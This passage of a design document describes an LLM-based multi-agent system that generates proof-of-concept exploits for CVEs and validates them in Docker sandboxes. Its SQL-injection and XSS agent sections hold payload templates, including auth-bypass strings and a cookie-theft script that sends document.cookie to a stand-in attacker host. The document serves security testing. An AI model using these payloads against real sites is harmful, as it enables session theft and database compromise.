CREATE INDEX idx_audit_logs_category_timestamp ON audit_logs(event_category, timestamp);
```

### 4.3 Data Flow Diagram

```
┌──────────────────────────────────────────────────────────────────────────┐
│                           DATA FLOW                                       │
│                                                                          │
│  ┌─────────┐    ┌─────────┐    ┌─────────┐    ┌─────────┐    ┌────────┐│
│  │   NVD   │    │ GitHub  │    │Reference│    │  LLM    │    │ Docker ││
│  │   API   │    │   API   │    │  URLs   │    │  APIs   │    │  SDK   ││
│  └────┬────┘    └────┬────┘    └────┬────┘    └────┬────┘    └────┬───┘│
│       │              │              │              │              │     │
│       ▼              ▼              ▼              │              │     │
│  ┌────────────────────────────────────────┐       │              │     │
│  │            Scraper Agent               │       │              │     │
│  │  • Parse CVE data                      │       │              │     │
│  │  • Extract metadata                    │       │              │     │
│  │  • Fetch references                    │       │              │     │
│  └────────────────┬───────────────────────┘       │              │     │
│                   │                               │              │     │
│                   ▼                               │              │     │
│  ┌────────────────────────────────────────┐       │              │     │
│  │     PostgreSQL: vulnerabilities        │       │              │     │
│  │     PostgreSQL: source_code            │       │              │     │
│  └────────────────┬───────────────────────┘       │              │     │
│                   │                               │              │     │
│                   ▼                               ▼              │     │
│  ┌────────────────────────────────────────────────────┐         │     │
│  │              Analyzer Agent                         │         │     │
│  │  • Query vulnerability data                        │         │     │
│  │  • Send to LLM for analysis                        │         │     │
│  │  • Parse structured response                       │         │     │
│  └────────────────┬───────────────────────────────────┘         │     │
│                   │                                              │     │
│                   ▼                                              │     │
│  ┌────────────────────────────────────────────────────┐         │     │
│  │              Generator Agent                        │◄────────┘     │
│  │  • Select specialized agent                        │               │
│  │  • Generate exploit code                           │               │
│  │  • Store attempt                                   │               │
│  └────────────────┬───────────────────────────────────┘               │
│                   │                                                    │
│                   ▼                                                    │
│  ┌────────────────────────────────────────┐                           │
│  │  PostgreSQL: exploit_attempts          │                           │
│  └────────────────┬───────────────────────┘                           │
│                   │                                                    │
│                   ▼                                                    │
│  ┌────────────────────────────────────────────────────┐               │
│  │              Validator Agent                        │◄──────────────┘
│  │  • Build Docker environment                        │
│  │  • Execute exploit in sandbox                      │
│  │  • Capture evidence                                │
│  │  • Update validation status                        │
│  └────────────────┬───────────────────────────────────┘
│                   │
│                   ▼
│  ┌────────────────────────────────────────┐
│  │              Reporter Agent            │
│  │  • Aggregate all data                  │
│  │  • Generate reports (MD/PDF/HTML)      │
│  │  • Store in database                   │
│  └────────────────┬───────────────────────┘
│                   │
│                   ▼
│  ┌────────────────────────────────────────┐
│  │  PostgreSQL: reports                   │
│  │  File System: report files             │
│  └────────────────────────────────────────┘
│                                                                          │
└──────────────────────────────────────────────────────────────────────────┘
```

---

## 5. Interface Design

### 5.1 REST API Design

#### 5.1.1 API Structure

```
/api/v1/
├── workflows/
│   ├── POST   /              # Create workflow
│   ├── POST   /batch         # Create multiple workflows
│   ├── GET    /              # List workflows
│   ├── GET    /{id}          # Get workflow status
│   ├── DELETE /{id}          # Cancel workflow
│   └── GET    /{id}/report   # Download report
│
├── vulnerabilities/
│   ├── GET    /              # List vulnerabilities
│   ├── GET    /{cve_id}      # Get vulnerability details
│   └── GET    /search        # Semantic search
│
├── metrics/
│   ├── GET    /              # System metrics
│   ├── GET    /workflows     # Workflow statistics
│   ├── GET    /agents        # Agent health
│   ├── GET    /cache         # Cache statistics
│   └── GET    /costs         # LLM API costs
│
└── health/
    ├── GET    /              # Basic health check
    ├── GET    /live          # Liveness probe
    └── GET    /ready         # Readiness probe
```

#### 5.1.2 API Models

```python
# src/api/models.py

class WorkflowCreateRequest(BaseModel):
    """Request to create a new workflow"""
    cve_id: str = Field(..., pattern=r"^CVE-\d{4}-\d{4,}$")
    priority: Priority = Priority.NORMAL
    options: Optional[WorkflowOptions] = None

class WorkflowCreateResponse(BaseModel):
    """Response after creating workflow"""
    workflow_id: str
    status: str
    cve_id: str
    created_at: datetime

class WorkflowStatusResponse(BaseModel):
    """Detailed workflow status"""
    workflow_id: str
    cve_id: str
    status: WorkflowState
    current_stage: str
    progress_percentage: float
    started_at: datetime
    completed_at: Optional[datetime]
    error: Optional[str]
    result: Optional[WorkflowResult]

class WorkflowResult(BaseModel):
    """Workflow execution result"""
    vulnerability_type: str
    exploit_generated: bool
    validation_success: bool
    report_path: Optional[str]
    attempt_count: int

class BatchWorkflowRequest(BaseModel):
    """Request to create multiple workflows"""
    cve_ids: List[str] = Field(..., max_items=50)
    priority: Priority = Priority.NORMAL

class VulnerabilitySearchRequest(BaseModel):
    """Semantic search request"""
    query: str = Field(..., min_length=3)
    limit: int = Field(10, ge=1, le=100)
    vuln_type: Optional[str] = None
    min_cvss: Optional[float] = Field(None, ge=0, le=10)
```

#### 5.1.3 API Endpoints Implementation

```python
# src/api/routes/workflows.py

router = APIRouter(prefix="/api/v1/workflows", tags=["workflows"])

@router.post("/", response_model=WorkflowCreateResponse)
async def create_workflow(
    request: WorkflowCreateRequest,
    orchestrator: Orchestrator = Depends(get_orchestrator),
    api_key: APIKey = Depends(verify_api_key),
):
    """Create a new PoC generation workflow"""
    workflow_id = await orchestrator.submit_workflow(
        cve_id=request.cve_id,
        priority=request.priority,
        options=request.options,
    )

    return WorkflowCreateResponse(
        workflow_id=workflow_id,
        status="submitted",
        cve_id=request.cve_id,
        created_at=datetime.utcnow(),
    )

@router.get("/{workflow_id}", response_model=WorkflowStatusResponse)
async def get_workflow_status(
    workflow_id: str,
    orchestrator: Orchestrator = Depends(get_orchestrator),
    api_key: APIKey = Depends(verify_api_key),
):
    """Get workflow status and progress"""
    status = await orchestrator.get_workflow_status(workflow_id)
    if not status:
        raise HTTPException(status_code=404, detail="Workflow not found")
    return status

@router.delete("/{workflow_id}")
async def cancel_workflow(
    workflow_id: str,
    orchestrator: Orchestrator = Depends(get_orchestrator),
    api_key: APIKey = Depends(verify_api_key),
):
    """Cancel a running workflow"""
    success = await orchestrator.cancel_workflow(workflow_id)
    if not success:
        raise HTTPException(status_code=400, detail="Cannot cancel workflow")
    return {"status": "cancelled", "workflow_id": workflow_id}

@router.get("/{workflow_id}/report")
async def download_report(
    workflow_id: str,
    format: str = Query("markdown", enum=["markdown", "pdf", "html"]),
    db: AsyncSession = Depends(get_db),
    api_key: APIKey = Depends(verify_api_key),
):
    """Download generated report"""
    report = await get_report_by_workflow(db, workflow_id, format)
    if not report:
        raise HTTPException(status_code=404, detail="Report not found")

    return FileResponse(
        path=report.file_path,
        filename=f"report_{workflow_id}.{format}",
        media_type=MEDIA_TYPES[format],
    )
```

### 5.2 Authentication & Authorization

```python
# src/api/auth.py

class APIKeyAuth:
    """API Key authentication handler"""

    def __init__(self, db: AsyncSession):
        self.db = db

    async def verify(self, api_key: str) -> APIKeyInfo:
        """Verify API key and return associated info"""
        key_hash = hashlib.sha256(api_key.encode()).hexdigest()

        result = await self.db.execute(
            select(APIKey).where(APIKey.key_hash == key_hash)
        )
        key_record = result.scalar_one_or_none()

        if not key_record:
            raise HTTPException(
                status_code=401,
                detail="Invalid API key",
            )

        if key_record.expires_at and key_record.expires_at < datetime.utcnow():
            raise HTTPException(
                status_code=401,
                detail="API key expired",
            )

        return APIKeyInfo(
            id=key_record.id,
            tier=key_record.tier,
            rate_limit=RATE_LIMITS[key_record.tier],
        )

async def verify_api_key(
    x_api_key: str = Header(...),
    db: AsyncSession = Depends(get_db),
) -> APIKeyInfo:
    """FastAPI dependency for API key verification"""
    auth = APIKeyAuth(db)
    return await auth.verify(x_api_key)
```

### 5.3 Rate Limiting

```python
# src/api/rate_limit.py

class RateLimiter:
    """Redis-based rate limiter with sliding window"""

    RATE_LIMITS = {
        "free": 100,       # requests per hour
        "standard": 1000,
        "premium": 10000,
    }

    def __init__(self, redis: Redis):
        self.redis = redis

    async def check(self, key: str, tier: str) -> bool:
        """Check if request is within rate limit"""
        limit = self.RATE_LIMITS[tier]
        window = 3600  # 1 hour in seconds

        now = time.time()
        window_start = now - window

        pipe = self.redis.pipeline()
        pipe.zremrangebyscore(key, 0, window_start)
        pipe.zadd(key, {str(now): now})
        pipe.zcard(key)
        pipe.expire(key, window)

        results = await pipe.execute()
        request_count = results[2]

        return request_count <= limit

    async def get_remaining(self, key: str, tier: str) -> int:
        """Get remaining requests in current window"""
        limit = self.RATE_LIMITS[tier]
        count = await self.redis.zcard(key)
        return max(0, limit - count)
```

---

## 6. Agent Design

### 6.1 Agent Lifecycle

```
┌─────────────────────────────────────────────────────────────────┐
│                      Agent Lifecycle                             │
│                                                                 │
│    ┌──────────┐                                                 │
│    │ Created  │                                                 │
│    └────┬─────┘                                                 │
│         │ initialize()                                          │
│         ▼                                                       │
│    ┌──────────┐                                                 │
│    │  Init    │                                                 │
│    └────┬─────┘                                                 │
│         │ register()                                            │
│         ▼                                                       │
│    ┌──────────────┐    heartbeat_timeout    ┌──────────────┐   │
│    │  Registered  │◄────────────────────────│  Unhealthy   │   │
│    └──────┬───────┘                         └──────────────┘   │
│           │ start()                                  ▲          │
│           ▼                                          │          │
│    ┌──────────┐     error/timeout     ┌──────────┐  │          │
│    │  Active  │──────────────────────►│  Error   │──┘          │
│    └────┬─────┘                       └──────────┘             │
│         │                                                       │
│         │ process_message()                                     │
│         │                                                       │
│    ┌────┴────┐                                                 │
│    │         │                                                 │
│    ▼         ▼                                                 │
│ ┌──────┐ ┌──────┐                                              │
│ │ Idle │ │ Busy │◄──┐                                          │
│ └──────┘ └──┬───┘   │ new_message()                           │
│             │       │                                          │
│             └───────┘                                          │
│                      task_complete()                           │
│                                                                 │
│         │ shutdown()                                            │
│         ▼                                                       │
│    ┌──────────┐                                                 │
│    │ Stopped  │                                                 │
│    └──────────┘                                                 │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

### 6.2 Specialized Exploit Agents

#### 6.2.1 SQL Injection Agent

```python
# src/agents/specialized_exploits/sqli_agent.py

class SQLiAgent(SpecializedExploitAgent):
    """SQL Injection exploit generation agent"""

    ATTACK_TECHNIQUES = [
        "union_based",
        "boolean_blind",
        "time_blind",
        "error_based",
        "stacked_queries",
    ]

    PAYLOAD_TEMPLATES = {
        "union_based": [
            "' UNION SELECT {columns} FROM {table}--",
            "' UNION ALL SELECT {columns} FROM {table}--",
            "') UNION SELECT {columns} FROM {table}--",
        ],
        "boolean_blind": [
            "' AND 1=1--",
            "' AND 1=2--",
            "' OR '1'='1",
        ],
        "time_blind": [
            "'; WAITFOR DELAY '0:0:5'--",
            "' AND SLEEP(5)--",
            "'; SELECT pg_sleep(5)--",
        ],
        "auth_bypass": [
            "' OR '1'='1'--",
            "admin'--",
            "' OR 1=1#",
        ],
    }

    async def generate(self, context: VulnerabilityContext) -> ExploitCode:
        """Generate SQL injection exploit"""

        # Determine database type from context
        db_type = self._detect_db_type(context)

        # Select appropriate technique
        technique = self._select_technique(context)

        # Generate exploit code
        if context.use_llm:
            code = await self._llm_generate(context, technique, db_type)
        else:
            code = self._template_generate(context, technique, db_type)

        return ExploitCode(
            code=code,
            language="python",
            technique=technique,
            metadata={
                "db_type": db_type,
                "payload_count": len(self.PAYLOAD_TEMPLATES[technique]),
            },
        )

    def _detect_db_type(self, context: VulnerabilityContext) -> str:
        """Detect database type from vulnerability context"""
        description = context.description.lower()

        if "mysql" in description:
            return "mysql"
        elif "postgresql" in description or "postgres" in description:
            return "postgresql"
        elif "mssql" in description or "sql server" in description:
            return "mssql"
        elif "oracle" in description:
            return "oracle"
        elif "sqlite" in description:
            return "sqlite"

        return "generic"
```

#### 6.2.2 XSS Agent

```python
# src/agents/specialized_exploits/xss_agent.py

class XSSAgent(SpecializedExploitAgent):
    """Cross-Site Scripting exploit generation agent"""

    XSS_TYPES = ["reflected", "stored", "dom_based"]

    PAYLOAD_TEMPLATES = {
        "basic": [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
        ],
        "filter_bypass": [
            "<ScRiPt>alert('XSS')</ScRiPt>",
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            "<img src=x onerror=eval(atob('YWxlcnQoJ1hTUycp'))>",
        ],
        "dom_based": [
            "javascript:alert('XSS')",
            "#<script>alert('XSS')</script>",
        ],
        "cookie_theft": [
            "<script>new Image().src='http://attacker.com/steal?c='+document.cookie</script>",
        ],
    }

    async def generate(self, context: VulnerabilityContext) -> ExploitCode:
        """Generate XSS exploit"""

        # Determine XSS type
        xss_type = self._detect_xss_type(context)

        # Check for WAF indicators
        has_waf = self._detect_waf(context)

        # Generate exploit
        if context.use_llm:
            code = await self._llm_generate(context, xss_type, has_waf)
        else:
            code = self._template_generate(context, xss_type, has_waf)

        return ExploitCode(
            code=code,
            language="python",
            technique=xss_type,
            metadata={
                "xss_type": xss_type,
                "waf_bypass": has_waf,
            },
        )
```

### 6.3 LLM Integration

```python
# src/agents/llm_integration.py

class LLMExploitGenerator:
    """LLM-powered exploit generation"""

    SYSTEM_PROMPT = """You are a security researcher generating proof-of-concept
    exploits for authorized vulnerability testing. Generate Python code that:
    1. Is safe and controlled
    2. Demonstrates the vulnerability clearly
    3. Includes proper error handling
    4. Can be executed in an isolated sandbox
    """

    def __init__(self, provider: str = "openai"):
        self.llm = self._init_llm(provider)
        self.parser = PydanticOutputParser(pydantic_object=ExploitOutput)

    async def generate(
        self,
        vulnerability: VulnerabilityContext,
        technique: str,
        previous_attempt: Optional[str] = None,
        feedback: Optional[str] = None,
    ) -> str:
        """Generate exploit code using LLM"""

        prompt = self._build_prompt(
            vulnerability,
            technique,
            previous_attempt,
            feedback,
        )

        response = await self.llm.agenerate([prompt])

        # Parse and validate output
        exploit_output = self.parser.parse(response.generations[0].text)

        return exploit_output.code

    def _build_prompt(
        self,
        vulnerability: VulnerabilityContext,
        technique: str,
        previous_attempt: Optional[str],
        feedback: Optional[str],
    ) -> str:
        """Build prompt for exploit generation"""

        prompt_parts = [
            f"CVE: {vulnerability.cve_id}",
            f"Type: {vulnerability.vuln_type}",
            f"Description: {vulnerability.description}",
            f"Technique: {technique}",
        ]

        if vulnerability.source_code:
            prompt_parts.append(f"Vulnerable Code:\n{vulnerability.source_code}")

        if previous_attempt:
            prompt_parts.append(f"Previous Attempt:\n{previous_attempt}")

        if feedback:
            prompt_parts.append(f"Feedback: {feedback}")

        prompt_parts.append(
            "Generate a Python PoC exploit script. "
            "Output ONLY the code, no explanations."
        )

        return "\n\n".join(prompt_parts)
```

---

## 7. Security Design

### 7.1 Sandbox Architecture

```
┌─────────────────────────────────────────────────────────────────────────┐
│                        Sandbox Security Layers                           │
│                                                                         │
│  ┌───────────────────────────────────────────────────────────────────┐ │
│  │                     Host System                                    │ │
│  │  ┌─────────────────────────────────────────────────────────────┐ │ │
│  │  │                  Docker Daemon                               │ │ │
│  │  │  ┌─────────────────────────────────────────────────────────┐│ │ │
│  │  │  │              Isolated Network (none)                    ││ │ │
│  │  │  │  ┌─────────────────────────────────────────────────────┐││ │ │
│  │  │  │  │           Sandbox Container                          │││ │ │
│  │  │  │  │                                                      │││ │ │
│  │  │  │  │  ┌────────────────────────────────────────────────┐ │││ │ │
│  │  │  │  │  │  Resource Limits                                │ │││ │ │
│  │  │  │  │  │  • CPU: 50% quota                               │ │││ │ │
│  │  │  │  │  │  • Memory: 512MB                                │ │││ │ │
│  │  │  │  │  │  • Disk: 1GB                                    │ │││ │ │
│  │  │  │  │  │  • PIDs: 100                                    │ │││ │ │
│  │  │  │  │  └────────────────────────────────────────────────┘ │││ │ │
│  │  │  │  │                                                      │││ │ │
│  │  │  │  │  ┌────────────────────────────────────────────────┐ │││ │ │
│  │  │  │  │  │  Security Options                               │ │││ │ │
│  │  │  │  │  │  • User: nobody (non-root)                      │ │││ │ │
│  │  │  │  │  │  • Read-only root filesystem                    │ │││ │ │
│  │  │  │  │  │  • No new privileges                            │ │││ │ │
│  │  │  │  │  │  • Dropped capabilities                         │ │││ │ │
│  │  │  │  │  │  • Seccomp profile                              │ │││ │ │
│  │  │  │  │  └────────────────────────────────────────────────┘ │││ │ │
│  │  │  │  │                                                      │││ │ │
│  │  │  │  │  ┌────────────────────────────────────────────────┐ │││ │ │
│  │  │  │  │  │  Exploit Execution                              │ │││ │ │
│  │  │  │  │  │  /tmp/exploit.py (writable temp)               │ │││ │ │
│  │  │  │  │  └────────────────────────────────────────────────┘ │││ │ │
│  │  │  │  │                                                      │││ │ │
│  │  │  │  └──────────────────────────────────────────────────────┘││ │ │
│  │  │  └─────────────────────────────────────────────────────────┘│ │ │
│  │  └─────────────────────────────────────────────────────────────┘ │ │
│  └───────────────────────────────────────────────────────────────────┘ │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### 7.2 Container Security Configuration

```python
# src/agents/environment_builder/docker_manager.py

class SecureContainerConfig:
    """Security configuration for sandbox containers"""

    @staticmethod
    def get_config(vuln_type: str) -> Dict[str, Any]:
        return {
            # Resource limits
            "mem_limit": "512m",
            "memswap_limit": "512m",
            "cpu_quota": 50000,  # 50% of one CPU
            "cpu_period": 100000,
            "pids_limit": 100,

            # Network isolation
            "network_mode": "none",

            # Security options
            "user": "nobody",
            "read_only": True,
            "security_opt": [
                "no-new-privileges:true",
                "seccomp=default",
            ],

            # Capability dropping
            "cap_drop": ["ALL"],
            "cap_add": [],  # No capabilities

            # Filesystem
            "tmpfs": {
                "/tmp": "size=100M,mode=1777",
            },

            # Environment
            "environment": {
                "HOME": "/tmp",
                "PYTHONDONTWRITEBYTECODE": "1",
            },

            # Auto cleanup
            "auto_remove": False,  # Manual cleanup after evidence collection

            # Timeout
            "stop_timeout": 10,
        }
```

### 7.3 API Security

```python
# src/api/security.py

class SecurityMiddleware:
    """Security middleware for API protection"""

    async def __call__(self, request: Request, call_next):
        # Add security headers
        response = await call_next(request)

        response.headers["X-Content-Type-Options"] = "nosniff"
        response.headers["X-Frame-Options"] = "DENY"
        response.headers["X-XSS-Protection"] = "1; mode=block"
        response.headers["Strict-Transport-Security"] = "max-age=31536000"
        response.headers["Content-Security-Policy"] = "default-src 'self'"

        return response

class InputValidator:
    """Input validation for API requests"""

    CVE_PATTERN = re.compile(r"^CVE-\d{4}-\d{4,}$")

    @classmethod
    def validate_cve_id(cls, cve_id: str) -> bool:
        """Validate CVE ID format"""
        return bool(cls.CVE_PATTERN.match(cve_id))

    @classmethod
    def sanitize_output(cls, data: Dict) -> Dict:
        """Sanitize output data to prevent information leakage"""
        sensitive_fields = ["api_key", "password", "token", "secret"]

        def redact(obj):
            if isinstance(obj, dict):
                return {
                    k: "[REDACTED]" if k.lower() in sensitive_fields else redact(v)
                    for k, v in obj.items()
                }
            elif isinstance(obj, list):
                return [redact(item) for item in obj]
            return obj

        return redact(data)
```

### 7.4 Audit Logging

```python
# src/monitoring/audit.py

class AuditLogger:
    """Comprehensive audit logging"""

    def __init__(self, db: AsyncSession):
        self.db = db

    async def log(
        self,
        event_type: str,
        category: str,
        description: str,
        cve_id: Optional[str] = None,
        agent_id: Optional[str] = None,
        data: Optional[Dict] = None,
        success: bool = True,
        error: Optional[str] = None,
    ):
        """Log audit event"""
        log_entry = AuditLog(
            event_type=event_type,
            event_category=category,
            event_description=description,
            cve_id=cve_id,
            agent_id=agent_id,
            event_data=data,
            success=success,
            error_message=error,
            timestamp=datetime.utcnow(),
        )

        self.db.add(log_entry)
        await self.db.commit()

    async def log_exploit_attempt(
        self,
        cve_id: str,
        agent_id: str,
        attempt_number: int,
        success: bool,
        execution_time: float,
    ):
        """Log exploit attempt with detailed metadata"""
        await self.log(
            event_type="exploit_attempt",
            category="exploitation",
            description=f"Exploit attempt #{attempt_number} for {cve_id}",
            cve_id=cve_id,
            agent_id=agent_id,
            data={
                "attempt_number": attempt_number,
                "execution_time_seconds": execution_time,
            },
            success=success,
        )
```

---

## 8. Deployment Design

### 8.1 Docker Compose Configuration

```yaml
# docker-compose.yml

version: '3.8'

services:
  api:
    build:
      context: .
      dockerfile: docker/Dockerfile
    ports:
      - "8000:8000"
    environment:
      - DATABASE_URL=postgresql://pocgen:password@postgres:5432/poc_generator
      - REDIS_URL=redis://redis:6379
      - OPENAI_API_KEY=${OPENAI_API_KEY}
    depends_on:
      - postgres
      - redis
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
    deploy:
      resources:
        limits:
          cpus: '2'
          memory: 4G

  postgres:
    image: pgvector/pgvector:pg15
    environment:
      - POSTGRES_USER=pocgen
      - POSTGRES_PASSWORD=password
      - POSTGRES_DB=poc_generator
    volumes:
      - postgres_data:/var/lib/postgresql/data
    ports:
      - "5432:5432"

  redis:
    image: redis:7-alpine
    ports:
      - "6379:6379"
    volumes:
      - redis_data:/data

  prometheus:
    image: prom/prometheus:latest
    ports:
      - "9090:9090"
    volumes:
      - ./monitoring/prometheus.yml:/etc/prometheus/prometheus.yml
    profiles:
      - monitoring

  grafana:
    image: grafana/grafana:latest
    ports:
      - "3000:3000"
    volumes:
      - grafana_data:/var/lib/grafana
      - ./monitoring/grafana/dashboards:/etc/grafana/provisioning/dashboards
    profiles:
      - monitoring

  jaeger:
    image: jaegertracing/all-in-one:latest
    ports:
      - "16686:16686"
      - "14268:14268"
    profiles:
      - monitoring

volumes:
  postgres_data:
  redis_data:
  grafana_data:
```

### 8.2 Kubernetes Configuration

```yaml
# k8s/deployment.yaml

apiVersion: apps/v1
kind: Deployment
metadata:
  name: poc-generator
  labels:
    app: poc-generator
spec:
  replicas: 3
  selector:
    matchLabels:
      app: poc-generator
  template:
    metadata:
      labels:
        app: poc-generator
    spec:
      containers:
        - name: api
          image: poc-generator:latest
          ports:
            - containerPort: 8000
          env:
            - name: DATABASE_URL
              valueFrom:
                secretKeyRef:
                  name: poc-gen-secrets
                  key: database-url
            - name: REDIS_URL
              valueFrom:
                secretKeyRef:
                  name: poc-gen-secrets
                  key: redis-url
            - name: OPENAI_API_KEY
              valueFrom:
                secretKeyRef:
                  name: poc-gen-secrets
                  key: openai-api-key
          resources:
            requests:
              cpu: "500m"
              memory: "1Gi"
            limits:
              cpu: "2000m"
              memory: "4Gi"
          livenessProbe:
            httpGet:
              path: /health/live
              port: 8000
            initialDelaySeconds: 30
            periodSeconds: 10
          readinessProbe:
            httpGet:
              path: /health/ready
              port: 8000
            initialDelaySeconds: 5
            periodSeconds: 5
          volumeMounts:
            - name: docker-socket
              mountPath: /var/run/docker.sock
      volumes:
        - name: docker-socket
          hostPath:
            path: /var/run/docker.sock
---
apiVersion: v1
kind: Service
metadata:
  name: poc-generator-service
spec:
  selector:
    app: poc-generator
  ports:
    - port: 80
      targetPort: 8000
  type: LoadBalancer
```

### 8.3 Monitoring Configuration

```yaml
# monitoring/prometheus.yml

global:
  scrape_interval: 15s
  evaluation_interval: 15s

scrape_configs:
  - job_name: 'poc-generator'
    static_configs:
      - targets: ['api:8000']
    metrics_path: '/metrics'

  - job_name: 'postgres'
    static_configs:
      - targets: ['postgres-exporter:9187']

  - job_name: 'redis'
    static_configs:
      - targets: ['redis-exporter:9121']

alerting:
  alertmanagers:
    - static_configs:
        - targets: ['alertmanager:9093']

rule_files:
  - '/etc/prometheus/rules/*.yml'
```

---

## 9. Appendices

### 9.1 Project Structure

```
poc-generator/
├── src/
│   ├── agents/
│   │   ├── __init__.py
│   │   ├── base_agent.py
│   │   ├── scraper_agent.py
│   │   ├── analyzer_agent.py
│   │   ├── generator_agent.py
│   │   ├── validator_agent.py
│   │   ├── reporting_agent.py
│   │   ├── specialized_exploits/
│   │   │   ├── sqli_agent.py
│   │   │   ├── xss_agent.py
│   │   │   ├── cmdi_agent.py
│   │   │   ├── path_traversal_agent.py
│   │   │   ├── ssrf_agent.py
│   │   │   ├── auth_bypass_agent.py
│   │   │   └── deserialization_agent.py
│   │   └── environment_builder/
│   │       ├── builder.py
│   │       ├── cache.py
│   │       ├── docker_manager.py
│   │       └── templates/
│   ├── api/
│   │   ├── __init__.py
│   │   ├── server.py
│   │   ├── auth.py
│   │   ├── rate_limit.py
│   │   ├── models.py
│   │   └── routes/
│   │       ├── workflows.py
│   │       ├── vulnerabilities.py
│   │       ├── metrics.py
│   │       └── health.py
│   ├── communication/
│   │   ├── __init__.py
│   │   ├── message_broker.py
│   │   ├── protocol.py
│   │   └── agent_registry.py
│   ├── data_ingestion/
│   │   ├── scrapers/
│   │   │   ├── nvd_scraper.py
│   │   │   ├── github_scraper.py
│   │   │   └── reference_scraper.py
│   │   └── knowledge_module/
│   │       ├── models.py
│   │       ├── repositories.py
│   │       └── vector_store.py
│   ├── orchestration/
│   │   ├── __init__.py
│   │   ├── orchestrator.py
│   │   ├── parallel_executor.py
│   │   └── state_machine.py
│   ├── learning/
│   │   ├── __init__.py
│   │   ├── learning_engine.py
│   │   ├── pattern_library.py
│   │   └── feedback_loop.py
│   ├── reporting/
│   │   ├── __init__.py
│   │   ├── markdown_generator.py
│   │   ├── pdf_generator.py
│   │   └── html_generator.py
│   ├── monitoring/
│   │   ├── __init__.py
│   │   ├── metrics.py
│   │   ├── tracing.py
│   │   └── audit.py
│   ├── notifications/
│   │   ├── __init__.py
│   │   ├── email.py
│   │   ├── slack.py
│   │   └── teams.py
│   └── config/
│       ├── __init__.py
│       └── settings.py
├── tests/
│   ├── unit/
│   ├── integration/
│   └── api/
├── docker/
│   ├── Dockerfile
│   └── docker-compose.prod.yml
├── k8s/
│   ├── deployment.yaml
│   ├── service.yaml
│   └── configmap.yaml
├── monitoring/
│   ├── prometheus.yml
│   └── grafana/
├── alembic/
│   └── versions/
├── pyproject.toml
├── docker-compose.yml
└── README.md
```

### 9.2 Configuration Schema

```python
# src/config/settings.py

from pydantic_settings import BaseSettings

class Settings(BaseSettings):
    """Application configuration"""

    # Database
    DATABASE_HOST: str = "localhost"
    DATABASE_PORT: int = 5432
    DATABASE_USER: str = "pocgen"
    DATABASE_PASSWORD: str
    DATABASE_NAME: str = "poc_generator"

    # Redis
    REDIS_HOST: str = "localhost"
    REDIS_PORT: int = 6379

    # LLM Providers
    LLM_OPENAI_API_KEY: str
    LLM_ANTHROPIC_API_KEY: Optional[str] = None
    LLM_DEFAULT_PROVIDER: str = "openai"
    LLM_DEFAULT_MODEL: str = "gpt-4"

    # Scrapers
    SCRAPER_NVD_API_KEY: Optional[str] = None
    SCRAPER_GITHUB_TOKEN: Optional[str] = None

    # API
    API_HOST: str = "0.0.0.0"
    API_PORT: int = 8000
    API_WORKERS: int = 4

    # Docker
    DOCKER_TIMEOUT: int = 300
    DOCKER_MAX_CONTAINERS: int = 10

    # Cache
    CACHE_TTL: int = 3600
    CACHE_MAX_SIZE: int = 100

    # Parallel Execution
    PARALLEL_EXECUTOR_MAX_WORKERS: int = 5

    # Monitoring
    PROMETHEUS_ENABLED: bool = True
    TRACING_ENABLED: bool = True
    JAEGER_ENDPOINT: Optional[str] = None

    # Logging
    LOG_LEVEL: str = "INFO"

    class Config:
        env_file = ".env"
        env_file_encoding = "utf-8"
```

### 9.3 Error Codes

| Code | Name | Description |
|------|------|-------------|
| E001 | INVALID_CVE_ID | CVE ID format is invalid |
| E002 | CVE_NOT_FOUND | CVE not found in NVD |
| E003 | WORKFLOW_NOT_FOUND | Workflow ID does not exist |
| E004 | WORKFLOW_CANCELLED | Workflow was cancelled |
| E005 | SCRAPING_FAILED | Failed to scrape CVE data |
| E006 | ANALYSIS_FAILED | LLM analysis failed |
| E007 | GENERATION_FAILED | Exploit generation failed |
| E008 | VALIDATION_TIMEOUT | Sandbox execution timed out |
| E009 | CONTAINER_ERROR | Docker container error |
| E010 | RATE_LIMIT_EXCEEDED | API rate limit exceeded |
| E011 | AUTHENTICATION_FAILED | Invalid API key |
| E012 | INTERNAL_ERROR | Unexpected internal error |

---

**Document Control**

| Version | Date | Author | Changes |
|---------|------|--------|---------|
| 1.0 | December 2025 | Development Team | Initial release |
